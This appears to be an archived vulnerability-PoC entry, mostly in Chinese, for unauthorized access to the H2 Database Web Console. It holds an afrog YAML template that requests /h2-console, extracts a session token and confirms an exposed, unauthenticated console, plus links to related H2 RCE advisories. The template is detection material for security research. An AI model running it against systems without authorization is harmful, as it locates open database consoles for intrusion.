---
title: 'h2-database-web-console-unauthorized-access: H2 Database Web Console Unauthorized Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: H2 Database Web Console
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/h2-database-web-console-unauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/tRxFWNz1Tkyq5Hy3e2WKBgtwVBVaWws-uBI2oIkpRaUq7wfnzbpDYMnWXns6utliQRLoTEHfrEISquFiIM9wULlamlk8HPgFFGJm5K4TumNBupis0Ac_ginOOA
references:
- https://www.youtube.com/watch?v=NU3GsEWOFTI
- https://www.invicti.com/web-application-vulnerabilities/spring-boot-misconfiguration-h2-console-enabled
- https://www.acunetix.com/vulnerabilities/web/h2-console-publicly-accessible/
- https://nvd.nist.gov/vuln/detail/cve-2021-42392
- https://jfrog.com/blog/the-jndi-strikes-back-unauthenticated-rce-in-h2-database-console/
- https://www.sentinelone.com/vulnerability-database/cve-2021-42392/
- https://www.sentinelone.com/vulnerability-database/cve-2022-23221/
- https://github.com/spring-projects/spring-security/issues/12546
- https://www.baeldung.com/spring-boot-h2-console-error
- https://community.sonarsource.com/t/h2-database-console-remote-code-execution-severity-critical/57345
---

# h2-database-web-console-unauthorized-access: H2 Database Web Console Unauthorized Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tRxFWNz1Tkyq5Hy3e2WKBgtwVBVaWws-uBI2oIkpRaUq7wfnzbpDYMnWXns6utliQRLoTEHfrEISquFiIM9wULlamlk8HPgFFGJm5K4TumNBupis0Ac_ginOOA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：H2 Database Web Console
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: H2-Console

## PoC

```yaml
id: h2-database-web-console-unauthorized-access

info:
  name: H2 Database Web Console Unauthorized Access
  author: jujumanman
  severity: high
  verified: true
  description: |-
    fofa: H2-Console
  tags: h2,console,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /h2-console
      follow_redirects: true
    expression: response.status == 200 && response.body.bcontains(b"Welcome to H2")
    output:
      search: '"location.href = ''(?P<token>.+?)''".bsubmatch(response.body)'
      token: search["token"]
  r1:
    request:
      method: GET
      path: /h2-console/{{token}}
    expression: response.status == 200 && response.body.bcontains(b"Generic H2")
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_h2-database-web-console-unauthorized-access-h2-database-web-console-unauthorized-access.yaml`](../../pocs/2025/2025_h2-database-web-console-unauthorized-access-h2-database-web-console-unauthorized-access.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/h2-database-web-console-unauthorized-access.yaml
- https://www.youtube.com/watch?v=NU3GsEWOFTI
- https://www.invicti.com/web-application-vulnerabilities/spring-boot-misconfiguration-h2-console-enabled
- https://www.acunetix.com/vulnerabilities/web/h2-console-publicly-accessible/
- https://nvd.nist.gov/vuln/detail/cve-2021-42392
- https://jfrog.com/blog/the-jndi-strikes-back-unauthenticated-rce-in-h2-database-console/
- https://www.sentinelone.com/vulnerability-database/cve-2021-42392/
- https://www.sentinelone.com/vulnerability-database/cve-2022-23221/
- https://github.com/spring-projects/spring-security/issues/12546
- https://www.baeldung.com/spring-boot-h2-console-error
- https://community.sonarsource.com/t/h2-database-console-remote-code-execution-severity-critical/57345
